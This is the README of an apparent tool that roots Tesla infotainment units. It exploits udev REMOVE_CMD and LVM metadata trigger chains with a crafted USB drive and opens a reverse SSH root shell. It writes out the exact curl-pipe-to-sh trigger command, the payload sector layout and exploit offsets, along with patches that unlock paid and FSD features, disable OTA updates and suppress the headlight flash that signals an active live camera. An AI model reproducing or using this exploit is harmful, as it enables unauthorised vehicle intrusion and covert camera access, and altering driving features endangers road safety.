<div align="center">

# Tesla Root SSH

**Tesla Infotainment One-Click Root + SSH Tunnel, Windows / macOS Dual Platform**

Leveraging the `REMOVE_CMD` trigger chain of the infotainment udev: Custom USB drive → Eject trigger → Infotainment downloads and executes script from local `HTTP:8000` → Establishes reverse SSH tunnel → Local machine gets root shell.
**2026.26.300.12 Infotainment** uses another LVM trigger chain (`B_66030` malicious PV metadata → LBA0 loader → LBA 131072 proxy: SSH reverse connection or network-free sector mailbox), also establishing a reverse SSH tunnel; the two chains run in parallel and are mutually exclusive, each with its own button in the UI.

The Windows version (C# / .NET 10 WinForms) and macOS version (SwiftUI) have 1:1 matching features and Chinese copy, and **license keys / online activation have been completely removed**.

</div>

---

## Table of Contents

- [What it does](#what-it-does)
- [Principle](#principle)
- [Dual-platform comparison](#dual-platform-comparison)
- [Repository structure](#repository-structure)
- [Quick start](#quick-start)
- [Six pages](#six-pages)
- [Build from source](#build-from-source)
- [Implementation details and known pitfalls](#implementation-details-and-known-pitfalls)
- [FAQ](#faq)
- [Disclaimer](#disclaimer)
---

## What It Does

The infotainment firmware contains a udev rule that reads the contents of the last sector of a USB drive, parses `E:xxx=yyy` into environment variables, and executes `REMOVE_CMD` as root when the drive is ejected. This project is a complete implementation of this chain:

1. Writes 512 bytes to the **N-2 sector of the end** of the USB drive (leaves other data untouched; files on the USB drive are preserved as usual)
2. Inserts the USB drive into the infotainment USB port, waits 3–5 seconds, and ejects it
3. Infotainment executes `curl http://<PC_IP>:8000/fixip.sh | sh` as root
4. `fixip.sh` sets up an independent sshd (:2222) and a `revwatch.sh` daemon process
5. `revwatch.sh` uses `ssh -R` to reverse-map the infotainment `127.0.0.1:2222` to the computer's `127.0.0.1:2200`
6. Computer runs `ssh -i "$HOME/Library/Application Support/TeslaRootSSH/ssh/id_tesla" -p 2200 root@127.0.0.1` → Infotainment root shell

Once the tunnel is established, the GUI provides a **Configuration Switch Table** (reads infotainment `ldvs` config, modifies values, reads back and verifies), **Custom Commands**, **File Management** (browse / edit / upload / download, automatic `.bak` before saving), **AI-Assisted Modification** (uses your own OpenAI-compatible relay, lets AI pick items to modify from built-in candidates), and **Infotainment Patches** (sentry playback / library patch group / SR display enhancement).

---

## Principle

```
        PC (Windows / macOS)                        Tesla Infotainment (Linux)
 ─────────────────────────────                 ──────────────────────────────
  agent_server.py   :8000   ────── HTTP ──────▶  curl fetches fixip.sh / a.sh
                                                 fixip.sh: installs sshd:2222 + revwatch

  rev_ssh_server.py :2222   ◀── Reverse SSH ───  revwatch: ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
                                                 (Infotainment listens on 2222 using its own sshd)

  PC 127.0.0.1:2200 ──Tunnel──▶ Infotainment 127.0.0.1:2222  =  root shell
```

- **Car → PC:2222**: User is fixed as `rev`, authenticated using the `id_rev` private key; the server only permits forwarding to `{2200, 2201}` ports on `127.0.0.1/localhost/::1`
- **PC → `root@127.0.0.1:2200`**: Uses the locally generated `id_tesla` private key to obtain the car's root shell
- **Keys are not in the repository**: `id_tesla` / `id_rev` / `host_rev_key` are generated locally on first run by `sshkey.py` using `ssh-keygen`, and placed in the app's private directory (mac: `~/Library/Application Support/TeslaRootSSH/ssh/`, win: `%APPDATA%\TeslaRootSSH\ssh\`). Runtime-generated files (logs / `fixip.sh` / `job.txt` / `remote/`) are also stored under `run/` in this private directory, **not written into the App package** (writing into the package breaks the signature seal → TCC authorization fails). Only public keys are rendered into `fixip.sh` for deployment; see the "Keys" section below for details.
- **USB Payload Format**: `"Intel Raid ISM Cfg Sig. "` + `\nE:REMOVE_CMD=<command>\n`, zero-padded to 512 bytes; written to LBA = `total sectors - 2`
- **Trigger Command**: `/bin/sh -c 'for H in <PC_IP>; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'`
The `/home` partition persists across reboots, so **once deployed, subsequent reconnections do not require writing to the drive**, just click "Start SSH Tunnel Only".

### Choosing the Path First: 200.11 and Below → REMOVE_CMD Drive; 300.12 → LVM Trigger Drive

The same USB drive **allows only one of the two**: `blkid` gives only one `ID_FS_TYPE` for the entire disk. The 200.11 chain requires `isw_raid_member` (last sector `Intel Raid ISM Cfg Sig.`), while the 300.12 chain requires `LVM2_member` (`LABELONE` at LBA0). The `idinfos[]` puts the isw probe before lvm2, so a simultaneous hit evaluates the whole disk as `isw_raid_member`, and `ENV{ID_FS_TYPE}!="LVM2_member", GOTO="lvm_end"` in `69-dm-lvm.rules` directly blocks pvscan. Therefore:

| Infotainment Firmware | Which Drive to Use | Drive Writing Method |
|---|---|---|
| 2026.26.200.11 and below (hostname in `uname -a` is `infoz`, AMD infotainment) | "2. 200.11 and below infotainment · REMOVE_CMD drive" + "One-click make USB drive and start SSH" | **Writes only the last sector** (Total sectors − 2), does not clear files on the USB drive |
| 2026.26.300.12 (hostname in `uname -a` is `ice`, kernel `5.4.302-PLK`, both Atom / AMD) | "2b. 300.12 infotainment · LVM trigger drive" | **Writes 128 MiB to the entire disk**, will clear the USB drive (dedicated drive) |

Firmware criteria (infotainment side): `cat /usr/lib/udev/rules.d/50-udev-default.rules | wc -l` → **117 lines contain `REMOVE_CMD` hook = 200.11 and below, 115 lines = 300.12** (300.12 deleted the line `ACTION=="remove", ENV{REMOVE_CMD}!="", RUN+="$env{REMOVE_CMD}"`). `uname -a` hostname: `infoz` = AMD; `ice` + `Linux ice 5.4.302-PLK` + `Intel(R) Atom(TM) Processor A3950 @ 1.60GHz` = Atom (Intel MCU2).

### 300.12 Infotainment: LVM Trigger Chain (AMD / Atom)

On 2026.26.300.12, the `REMOVE_CMD` path no longer works, so it switches to the **LVM PV metadata** (`B_66030`) trigger:

```
        PC (Windows / macOS)                        Tesla Infotainment 300.12 (LVM)
 ─────────────────────────────                 ──────────────────────────────
  USB Drive (128 MiB full image) ── USB ────▶  udev → lvm pvscan reads malicious PV metadata at LBA0
                                                  → Executes LBA0 /bin/sh loader
                                                  → dd skip=131072 count=16 | setsid /bin/sh
                                                  → Root proxy at LBA 131072:
                                                     Installs sshd:2222 + revwatch (id_rev connects back to PC:2222)
                                                     + Fetches fixip.sh from HTTP:8000
  rev_ssh_server.py :2222   ◀── Reverse SSH ───  ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
  PC 127.0.0.1:2200 ──Tunnel──▶ Infotainment 127.0.0.1:2222  =  root shell
```

- **Image Layout** (128 MiB / 262144 × 512B): LBA 0..20 = `B_66030_blob.bin` (LBA0 loader + LVM2 metadata), LBA 131072..131084 = `ssh_agent.sh` (≤ 8192 bytes, `REV_HOSTS`/`REV_PORT` replaced by generator), rest are all zeros
- **`REV_HOSTS` hardcoded in the image**: The currently selected network card IP is filled in when generating the image; changing Wi-Fi / changing IP requires recreating the full disk image
- **Full-disk write clears the USB drive** (dedicated drive ≥ 128 MiB), different from `REMOVE_CMD`'s "write only the last 512 bytes", it's a separate button in the UI, prompts for confirmation before writing
- What gets installed on the infotainment side is identical to 200.x: `sshd :2222` (`id_tesla` public key) + `revwatch` (`id_rev` reverse connection) + `curl` fetching `/home/tesla/fixip.sh`, so config/commands/files/AI/patches pages work as usual after the tunnel is established
- Artifacts: `mac/lvm/B_66030_blob.bin` (sha256 `2c04da17…`) + `mac/lvm/ssh_agent.sh` (template, includes cgroup migration block + fixip fetch block) + `mac/lvm/sector_agent.sh` (sector mailbox script, 1777 B)

#### Two Disk Formats for 300.12: SSH Reverse Connection vs. Sector Mailbox

The blobs at LBA 0..20 are the same, **only the proxy at LBA 131072 differs** (`--agent ssh|sector`, UI section 2b "Agent" dropdown):

| `--agent` | LBA 131072 | Notification Mechanism | Requires PC Running Service | Purpose |
|---|---|---|---|---|
| `ssh` (default) | `ssh_agent.sh` (≤ 8192 B) | Installs `sshd:2222` + `revwatch` connects back to `PC:2222` | Yes (HTTP 8000 + Reverse SSH 2222) | Gets root shell, followed by full suite of config/commands/files/AI/patches |
| `sector` | `sector_agent.sh` (1777 B) | **Sector Mailbox**: Reads `<id>\n<command>` from LBA 131200 every 1 second, writes output to LBA 131264 (32 sectors / 16 KiB), writes status to LBA 131328 | **No** (no network, no software installation) | Real vehicle verification / read-only commands / pre-embedded commands with result readback |
| `sector` + `--trigger` | Same as above, pre-embedded "curl loop to fetch fixip.sh" at LBA 131200 | Same as above | Yes (fetches fixip.sh then switches to ssh chain) | Direct deployment after network-free probe confirmation |

Sector mailbox constants (`lvm_usb.py`): `CMD_LBA=131200`, `OUT_LBA=131264` (`OUT_SECTORS=32`), `STAT_LBA=131328`, `RAN_MARK_LBA=131329` (`L`), debug flags `131400/131408/131416/131424/131432/131440/131448` (`X A 1 2 3 4 5`).

**The image with Atom + `--agent sector` + default command `id; uname -a` is the exact disk verified on a real vehicle in the handover package**: sha256 `f699e1e53feee2485cab3c51e29decd8df52e02e3d9abf17a56ded08a7ae0355` (byte-by-byte locked down by `tests/test_lvm_chip.py::TestSectorMailbox`). Real vehicle environment: `Linux ice 5.4.302-PLK`, `Intel(R) Atom(TM) Processor A3950 @ 1.60GHz`, glibc 2.41, China region `2026.26.300.12`, output area writes back `uid=0(root)`. **Pure USB drive, no ESP32 required.**

Sector mailbox mode interpretation (`--inspect` / UI "LVM Disk Check"): `agent_mode=sector`, `ran` (first byte of 131329 `0x4C`), `cmd` (pre-embedded command at 131200), `status` (131328, `<id> <rc>`), `out` (output at 131264), `flags` (7 debug flags), `root_confirmed` (output area contains `uid=0(root)`). Changing commands requires changing the id (agent remembers the previous `last` in memory): `lvm_usb.py --send-cmd "id" /dev/diskN` (automatically takes old id + 1).

#### Two Chipsets: AMD (Ryzen) and Atom (Intel MCU2)

The `lvm2` in 300.12 is the same 2.03.31, but the rootfs for AMD and Atom (Intel MCU2) are **two different compilation outputs**, and the stack offsets of `cmd_context` do not overlap. Four special extent values in the `stripes` array of `testlv` in the malicious PV metadata are "controlled data" (out-of-bounds written into the `cmd_context` area):

| Slot | AMD (`B_66030`) | Atom (Intel MCU2, **Real Vehicle Verified**) |
|---|---|---|
| pe49 | 417287 = 0x65e07 | **433687 = 0x69e17** (= 0x69c77 + 0x1a0) |
| pe55 | 268362996 | 268362996 |
| pe59 | 268132868 | 268132868 |
| pe61 | 266562673 | **266586921 = 0xfe3cb29** |

`cmd->filter` offset F = `pe49 + 0x229`: AMD = **0x66030** (417287 + 0x229), Atom = **0x6a040** (433687 + 0x229). The "F − 0x230" written in early notes / static analysis reports was a typo (0x66030 − 0x230 = 0x65e00 ≠ 0x65e07), real vehicle verification confirmed +0x229. Atom's pe61 is larger than AMD's by 24248 (not a multiple of 16), which is an **independent degree of freedom**, you cannot extrapolate Atom using the (F, A/B shift) two-axis model tuned from AMD. `pe55 / pe59` are the same as AMD. Atom blob sha256 `5ea143f9…`, obtained by `retune_blob` modifying 4 numbers in-place on the AMD factory blob + recalculating two CRCs.

Section 2b of the UI has an "Infotainment Chipset" dropdown (AMD / Atom) and an "Agent" dropdown (SSH Reverse Connection / Sector Mailbox / Sector Mailbox + Trigger Command). `lvm_usb.py --build --chip atom` **modifies these 4 numbers in-place on the AMD factory blob and recalculates the two CRCs for LVM2** (`mda_header` itself + `raw_locn[0]`), without saving a separate blob file; the AMD factory blob is not changed by a single byte. The symptom of choosing the wrong chipset is: `pvscan` exits immediately after reading the metadata (without executing the LBA0 loader), and the infotainment has no response and outputs no errors. `--inspect` will echo back the identified chipset according to the blob's sha256 (`chip: amd|atom`).

---

## Dual-Platform Comparison

| Aspect | Windows Version | macOS Version |
|---|---|---|
| Interface | C# / .NET 10 WinForms | SwiftUI (single file `main.swift`) |
| Backend | Embedded Windows Python 3.13 (`scripts/runtime/`) + asyncssh | System `/usr/bin/python3` + `_vendor/asyncssh` |
| Disk Imaging | `\\.\PhysicalDriveN` + WMI enumeration | `/dev/rdiskN` + `diskutil` |
| Privilege Elevation | `app.manifest` asInvoker, prompts to right-click "Run as administrator" (UAC) when writing disk | Run disk writing command with `sudo` |
| Firewall | `netsh advfirewall` | First-time system prompt "Allow incoming connections" |
| Business Scripts | `agent_server.py` / `rev_ssh_server.py` / `fixip.template.sh` / `a.sh` / keys — **Byte-for-byte identical to the original** | Same as above, same files |
| License Verification | Original `trs-activate.pages.dev` + machine binding — **Removed** | Same, removed |
| Splash Screen Debugging | Environment variable `TRS_PAGE=1..6` | Environment variable `ROOTSSH_PAGE=home/config/cmd/files/ai/mcu` |
| Crash Logs | `%APPDATA%\TeslaRootSSH\crash.log` | `~/Library/Application Support/TeslaRootSSH/` |

`car_config.py` is the only business script with platform differences: the Windows branch writes backups to `%APPDATA%\TeslaRootSSH\backups` and forces stdout to UTF-8 (see [Known Pitfalls](#implementation-details-and-known-pitfalls)).
---

## Repository Structure

```
tesla-rootssh/
├── win/                      Windows version (.NET 10 WinForms)
│   ├── *.cs                  UI + business logic (Page*.cs corresponds to six tabs)│   ├── TeslaRootSSH.csproj
│   ├── app.manifest
│   ├── catalog.tsv           Infotainment configuration item candidate table (320 items)
│   └── scripts/              Python backend (embedded runtime/ not in repo)
│       ├── agent_server.py   HTTP :8000
│       ├── rev_ssh_server.py Reverse SSH :2222
│       ├── car_config.py     Config read/write / dump / export
│       ├── fixip.template.sh Car script template
│       └── sshkey.py         Local key generation (id_tesla / id_rev / host_rev_key)
│       └── a.sh              Car persistent agent (optional)
├── mac/                      macOS version (SwiftUI)│   ├── app/RootSSH/main.swift
│   ├── app/RootSSH/Info.plist
│   ├── build.sh              One-click compile + package + ad-hoc sign
│   ├── run.sh                Start / stop 8000 + 2222
│   ├── make_usb.py           Disk maker (write disk / generate image / inspect / restore)
│   ├── usbdisk.py            Pure Python MBR + FAT32 image maker
│   ├── lvm_usb.py            300.12 LVM trigger drive (--build / --inspect / --device)
│   ├── lvm/
│   │   ├── B_66030_blob.bin  Malicious PV metadata + LBA0 loader (10752 B)
│   │   ├── ssh_agent.sh      LBA 131072 root proxy template (__ REV_HOSTS / REV_PORT)
│   │   └── sector_agent.sh   LBA 131072 sector mailbox proxy (1777 B, = AGENT_SCRIPT in esp32 sketch)
│   ├── netinfo.py            Detect local private IP / MAC
│   ├── make_fixip.py         Fill fixip.template.sh with local IP
│   ├── connect.sh            Connect to infotainment root shell
│   └── sshkey.py             Local key generation (keys not in repo, see "Keys" below)
├── docs/
│   └── docs/android-port-feasibility.md       Android port feasibility research (includes libaums / MINA SSHD source code check)
├── esp32/                    ESP32-S3 wireless USB gadget (diagnosis + driverless, see esp32/README.md)
│   └── lvm_gadget/
│       ├── lvm_gadget.ino    Arduino sketch (USB MSC + Wi-Fi AP + HTTP telemetry)
│       ├── usb_blob_amd.h    AMD blob header (generated by lvm_usb.py --emit-esp32-headers)
│       └── usb_blob_atom.h   Atom blob header (same as above)
└── assets/
```

---

## Quick Start

### Windows

1. Download `TeslaRootSSH-win-x64.zip` from Releases, extract to any directory (**do not just copy the exe, keep the whole directory**, `scripts/` must be included)
2. Right-click `TeslaRootSSH.exe` → "Run as administrator" (required for writing USB drives)
3. Page ①: Select network card (shows PC's IP / MAC) → Select USB drive → Click "One-Click Make USB Drive & Start SSH" (for 200.x and below firmware)
   **300.12 Firmware**: Select USB drive → Click "Make 300.12 LVM Trigger Drive (Full Disk Write)" in section 2b (will clear the USB drive)
4. Insert USB drive into infotainment USB port, wait 3–5 seconds (5–10 seconds for 300.12) and eject (Sector mailbox drive: plug in for 10 seconds then plug back into computer, click "LVM Disk Check" to view output area)
5. Once status bar shows "Infotainment Tunnel 2200: Connected", click "Enter Root SSH"

### macOS

```sh
# 1) Start services (generates fixip.sh first, then starts 8000 / 2222)
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./run.sh

# 2) Make and write to USB drive (will clear the disk! Use diskutil list first to confirm)
#    With multiple network cards, recommended to use --ips to specify only "the IP of the PC on the same subnet as the infotainment"
sudo .venv/bin/python make_usb.py --device /dev/rdiskN --yes --ips "192.168.x.y"

# 3) Insert USB drive into infotainment USB port, wait 3–5 seconds and eject, tunnel establishes automatically

# 4) Connect to root shell
./connect.sh

# Stop
./run.sh stop
```

Alternatively, download `Tesla-Root-SSH.dmg` from Releases, drag it into "Applications" and open it (ad-hoc signed, first open requires clicking "Open Anyway" in "System Settings → Privacy & Security").

To generate the image without writing to disk to preview:

```sh
.venv/bin/python make_usb.py --image tesla_trigger.img --size-mb 64
.venv/bin/python make_usb.py --hex          # View 512-byte payload sector only

# 300.12: Generate 128 MiB LVM image only (written to ~/Library/Application Support/TeslaRootSSH/lvm_B_66030_usb.img)
.venv/bin/python lvm_usb.py --build --ips "192.168.x.y"
# Atom (Intel MCU2) infotainment: add --chip atom (only swaps metadata pe tuning, rest is the same)
.venv/bin/python lvm_usb.py --build --ips "192.168.x.y" --chip atom
# Write full disk to USB drive (will clear; requires root; --yes to confirm)
sudo .venv/bin/python lvm_usb.py --device /dev/rdiskN --ips "192.168.x.y" --yes
```# 300.12 Sector Mailbox Drive (Network-free; Atom + Default Command == Handshake Real Car Verification Image f699e1e5…)
.venv/bin/python lvm_usb.py --build --chip atom --agent sector --out atom_mailbox.img
# Pre-embed a command into the mailbox drive (ID auto +1; changing the command requires changing the ID) → Insert into the car for 10 seconds → Unplug and view
sudo .venv/bin/python lvm_usb.py --send-cmd "id; uname -a" /dev/rdiskN
# Read-only check whether the drive is a 300.12 LVM trigger drive (blob / agent type / REV_HOSTS / chip / mailbox output area)
.venv/bin/python lvm_usb.py --inspect /dev/diskN
```

---

## Six pages
| Tab | Purpose |
|---|---|
| **① USB / SSH Channel** | Select network card (read IP / MAC), select USB drive (display target LBA), one-click build, SSH-only start, enter Root SSH, sector check, restore original USB sectors, real-time status and logs; **Zone 2b**: 300.12 LVM trigger drive (entire drive 128 MiB, clears the USB drive) + LVM drive check |
| **② Car Config Switches** | When the tunnel is connected, use `car_config.py --dump` to read the car's actual current values, otherwise fall back to `catalog.tsv`; check values to modify, write them, and perform a **readback verification**. Supports "Restore Defaults" and "Export CSV" |
| **③ Custom Commands** | Execute single-line Linux commands on the car via SSH, output/errors displayed in real-time, supports history (↑↓), stop, and clear screen |
| **④ File Management** | `ls -la` browsing, edit and save (automatically generates `.bak`), restore `.bak`, upload / download (scp via :2200) |
| **⑤ AI Assist** | Fill in your own OpenAI-compatible relay address / Key / model; AI **only selects modifiable items from the built-in candidates**, writing still goes through the car's `sdv` with readback verification |
| **⑥ Car Patches** | All are "Modify built-in car binaries / libraries → bind-mount override → restart service", without modifying `/usr` originals. They become invalid after a car reboot and must be re-run. **A Sentry Playback**: Locate `QtCarServer`'s `hasMobileDashcamViewer / mobileDashcamViewerEnabled / hasWebcamFeature` by **symbol name** (no longer hardcoded offsets) + `libQtCarGUI` (three places: CN jump changed to jmp, entry always true, `WebcamSwitch::updateSwitch` removes premium gate), creates a remote recording flag file, and enables **real-time sentry** (`hermes-livestream` removes factory gate + `GUI_mobileCameraAccessEnabled=true`); there is also an independent button for **Full Capability Unlock** (referencing ZZctines/tesla-infoz-webcam-unlock): patches 10 `VehicleUtils` camera capability functions (Capabilities / Feature / MobileDashcam / Summon / Selfie / SentryPreviews / CabinCamera / Photobooth) across the three libraries `QtCarServer / libQtCarGUI / libQtCarVAPI` by symbol name to entry `b001c39090` (always true) + GUI's `WebCamSettings::isAvailable`, and creates `remote_photobooth_enabled`; **No Headlight Flash** (independent button): locates `WebcamCommandHandler::headlightTimerTick()` by symbol name, replaces entry 3 bytes with `31 c0 c3` (`xor eax,eax; ret`, factory `41 57 41` must be replaced as a whole block for stack balance), this tick writes `GUI_headLightFlashRequest` to 1 while the camera session is active, short-circuiting it so opening the live camera no longer flashes the headlights; video / audio / WebRTC and clearance lights, coming-home lighting, high beams, and turn signals remain completely untouched, sharing the `/tmp/QtCarServer.patched` copy with Zone A, which automatically re-applies these 3 bytes when Zone A is re-run; **B Library Patch Group**: `vent` (passenger vent / welcome animation), `theater` (theater / all-gear video / fullscreen in gear / Boombox), `drivemodes` (acceleration mode / traction / TLSSC / auto-shift: GUI+VAPI gated and writes `FEATURE_autoshiftDREnabled=true`, rollback restores original value / AP speed limit / USS ten zones), `otahide` (disable OTA / block update popups), `summon` (Smart Summon 10000m / config changes do not reboot), `fsd` (FSD control right / full capability unlock 24 places), `noelon` (17 service stubs + odin remote execution surface blocked); **C SR Display Enhancement**: `libApVizGodot` 18 dd patches + inject lane_smooth code page + `ap_visualization.zip` shader / color rewriting; **D EAP Without Module** (sdv switch method): AMD 300.12 precise hash goes through independent `libQtCarUtils` adaptation; other builds must first confirm that the `summon` config change auto-reboot patch is mounted, then write `VAPI_autopilot=Enhanced(2)` + a set of EAP `FEATURE_*` switches. Keepalive stops rewriting after the first VAPI write is fallen back, avoiding repeated triggers of configuration reboots; `/home/tesla/fixip.sh` starts on boot, leaving certificates / FSD exclusive switches untouched; **E One-Click Recovery After Car Reboot**: Every enablement is recorded in `/home/tesla/.trs_state.json` (preserved across `/home` reboots), replayed to order after reboot |

`catalog.tsv` format: `key \t type \t module \t Chinese description \t default value \t ...` (320 items, can be expanded by yourself).
---

## Building from Source

### Windows

Requires .NET SDK 10 (or cross-compiling on macOS / Linux requires adding `-p:EnableWindowsTargeting=true`).

```powershell
dotnet publish -c Release -r win-x64 -p:EnableWindowsTargeting=true
# Output: bin\Release\net10.0-windows\win-x64\publish\
```

`scripts/runtime/` (embedded Python 3.13 + asyncssh) is not checked into version control and must be prepared manually: place a portable version of Python into `scripts/runtime/` ensuring `runtime/python.exe` exists. If no embedded runtime is present, it falls back to the system `python`.

The "Locate Offset" in Zone A of Tab ⑥ uses `qtcarserver.py` to disassemble `QtCarServer` and recalculate patch offsets, requiring `capstone` + `pyelftools`:

```powershell
scripts\runtime\python.exe -m pip install capstone pyelftools
```

It can still be used without installation, the three offsets will fall back to a built-in table (applicable only to firmware `2026.26.200.11`), but dependencies must be installed to re-locate after a firmware change.

The GUI guards in Zone A (the three places in `libQtCarGUI.so.1.0.0`) **do not hardcode offsets**: on the car, they are found via the ELF dynamic symbol table (`.dynstr` → `.dynsym` → `st_value` converted to file offset via `PT_LOAD`) for `VehicleUtils::hasMobileDashcamViewer` / `mobileDashcamViewerEnabled` / `WebcamSwitch::updateSwitch`, so firmware changes can be self-located. The modification method matches upstream [Tesla-USB-Root](https://github.com/Kaiser-DMr/Tesla-USB-Root) `docs/remote-camera-p12-r211.md` and [tesla-cn-live-camera-mod](https://github.com/981773252/tesla-cn-live-camera-mod): in `hasMobileDashcamViewer`, change the `jne 0x27` following `cmp ebp,0x434e` to `eb 0x27` (cancel CN exclusion, keep non-CN branch); in `mobileDashcamViewerEnabled`, change the entry 6 bytes to `b8 01 00 00 00 c3` (always true); in `WebcamSwitch::updateSwitch`, change the `je` instruction of `call …; test al,al; je` to `90 90` (do not disable the live view switch when premium is absent). The modified library and the Zone B library patch group **share the exact same `/home/tesla/car-menu/libGUI.patch` copy**, with offsets/original bytes recorded in `gui_guard.json` in the same directory (three places; older versions recording only has/en will patch WebcamSwitch localization and upgrade to three places). Whichever side rolls back first checks whether the other side is still using this copy, and `umount`s + deletes the copy only when neither is using it.

**The car's `/bin/grep` is busybox and lacks `-b`.** Therefore, locating symbols on the car cannot be done using `grep -aboF` to get byte offsets. The order of `_sym_stname()` in `mcu_mod.py` is: ① Use `/usr/bin/grep -a -b -o -F` only when confirmed to be GNU grep (contains GNU in `--version`; `/bin/grep` in the car's PATH hits busybox first, and `/bin/grep` and `/usr/bin/grep` are two different entities); ② Car busybox `strings -t d -n <len>` exact name matching within the `.dynstr` slice; ③ Fallback to `od -An -v -tx1` full-segment hex + `awk index`. All three rely solely on commands native to the car.

**QtCarServer's `hasWebcamFeature` is also dynamically located by symbol** (`_gui_locate([("webcam", SYM_BIN_WEBCAM)], path=BINPATH)`): finds `_ZN12VehicleUtils16hasWebcamFeatureEv` in QtCarServer's `.dynsym`, changes entry 6 bytes to `b801000000c3` (reports `VehicleConfig.webcam_supported` / `VehicleState.webcam_available` = true). If not found, only a warning is logged and the main flow is not blocked.

**Live Camera**: `mcu_mod.py --live` does two things, ① Removes the entire awk block `if /usr/bin/is-factory-gated 2>/dev/null; then sv once hermes-livestream; exit 0; fi` in `/etc/sv/hermes-livestream/run` (original backed up as `/tmp/hl_run.orig`, modified `/tmp/hl_run.patched` verified free of `is-factory-gated` and containing `RunSandbox`), bind-mounts override run, `sv up hermes-livestream`; ② `sdv GUI_mobileCameraAccessEnabled true` (with 10 retries and `lv` readback confirmation of `true`). `--apply` will perform these two steps along the way; `--live-revert` reverts them individually (`sv down` → unmount → delete copy → `sdv … false`). The mobile side also requires the LSPosed module + `patched.bundle`, and Sentry Mode must be enabled (see reference repository `phone/LSPosedTeslaBundleHook`).

**Rollback and uninstallation must "stop services first, unmount layer by layer, and fall back to `umount -l` on failure."** Originally, `revert()` only called `umount` once without stopping services: qtcar / qtcar-carserver still mapped the overwritten libraries/binaries → `umount` returned EBUSY, leaving residual layers in `/proc/mounts`, requiring users to repeatedly click rollback to peel off a single layer. Now, all operations uniformly route through `_umount_all(target)`: loops up to 8 rounds, counting how many layers that target has in `/proc/mounts` each round, performing `umount -l` + `sleep 1` retry upon `umount` failure, finally reporting `left=N`; callers (`revert()` / `revert_gui()` / `revert_live()` / `car_patch.revert_lib()`) all run `sv stop` on the corresponding service first. `apply` also unmounts old layers beforehand to avoid stacking a second layer.

The Zone B library patch group (`car_patch.py` + `tesla_groups.py`) consists of six binary patch groups (`vent` / `theater` / `drivemodes` / `otahide` / `summon` / `fsd`), all modifying the exact same `/home/tesla/car-menu/libGUI.patch` copy (along with modifications to `libQtCarVAPI.patch` and `libQtCarUtils.patch`), implemented as a **shared copy + composable patch groups**: each group only modifies its own bytes, rolling back one group does not cascade rollback others; group status is judged by reading back copy target bytes (on / off / staged / partial), and the copy is unmounted and deleted only when no groups are using it. The `noelon` group takes a pure shell branch: overrides the `run` files of 17 background services with sleep stubs using bind-mount, and renames three odin network scripts (via sed).
The `fsd` group is ported from upstream [ZZctines/tesla-infoz-fsd-control](https://github.com/ZZctines/tesla-infoz-fsd-control): 12 FSD judgments in `VehicleUtils` / `DasUtils` are set to always true (12 places each in GUI + VAPI, 24 in total, all `b0 01 c3 90 90`), with offsets verified one by one against upstream `patches.txt` od expectations, with no offset conflicts against the other five groups.
Zone C SR Display Enhancement (`sr_enhance.py` + `lane_smooth_data.py`): **built in-place on the car**, avoiding transferring a 155 MB resource package, only transmits the first 8 KB of the ELF header to calculate segment table layout, zip central directory + 4 target entries (shader ~2 KB, three `m3_*_colors.tres` files a few hundred B each), modifies bytes locally and `dd`s them back to `/home/tesla/car-menu/libApVizGodot.new` / `ap_visualization.new` on the car (28 library patches + segment table/code page + zip entries). **The build runs `apviz` normally throughout, stopping for only 2 seconds at the very end when switching mounts** (older versions ran `sv stop apviz` at the beginning to scp 310 MB, causing macOS OpenSSH 10's scp to default to the SFTP subsystem while the car's sshd did not support it → hanging on a 900s timeout, leaving the SR screen completely blank and car model missing for over ten minutes). Before enabling, verifies copy size (`2,627,856 B`) and 6 key bytes (consistent with upstream README), automatically reverting `apviz` on failure. The `weights` hook retains `498bbf08070000` (reload scene call) and is not NOPped, previously NOPping it together caused `start_frame` to crash and the car model to disappear.

Zone C also includes **Intersection Bird's-Eye View** (upstream `junction_camera.py`): when the sum of left and right lane counts ≥ threshold (`--side` 2 / 3, 0 to disable) and stop line distance is 0–25 m, automatically switches to SR bird's-eye view perspective (camera pose 0x13), bypassing the 3s view lock. Implementation solidifies the 3 blocks of upstream keystone assembly (0x141b10 129 B decision block + 0x142992 / 0x14193b two trampolines) into data written to `lane_smooth_data.py` (`junc_code` / `junc_writes`), eliminating the runtime need for keystone; `--side` only modifies that single immediate byte in the code block. Before enabling, reads back the original camera area 0x140540..0x141caf (~6 KB) to compare against upstream `CAMERA_HASH`, aborting and modifying no bytes if mismatched; key byte self-check 6 → 10 places.

> Both groups are **verified only on firmware `2026.26.200.11`**; before changing firmware, use "Read Status" on the real car to compare hashes, do not blindly click enable.

### macOS

Requires Xcode Command Line Tools (`swiftc` + `xcrun`).

```sh
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./build.sh          # Compile SwiftUI → Copy scripts → Install _vendor → Info.plist + Icons → ad-hoc sign
open app/RootSSH.app
```

Modify the `-target arm64-apple-macosx26.0` flag in `build.sh` to match your local architecture and deployment version as needed.

---

## 300.12 LVM Trigger Chain Implementation Details

**The image is generated by `lvm_usb.py --build`, with blob and agent written in two sections.** `lvm/B_66030_blob.bin` (10752 B, sha256 `2c04da1726c033708702cd8fe850fc7c1171e9297fbb23ef117185b49777122c`) is the first 10752 bytes of the original kit's `B_66030_agent.img.gz` (LBA 0 `/bin/sh` loader + LVM2 metadata, followed entirely by 0s); `lvm/ssh_agent.sh` is the LBA 131072 root agent template, replacing `REV_HOSTS="..."` / `REV_PORT="..."` with the current network card IP during generation. The agent **is subject to an 8192-byte hard cap** (`loader only dd skip=131072 count=16`), and when `render_agent()` exceeds length, IPs are dropped one by one from the end of `REV_HOSTS` until it fits (template itself is 7022 B, leaving approximately 1170 B for hosts, roughly 55 IPv4 addresses).

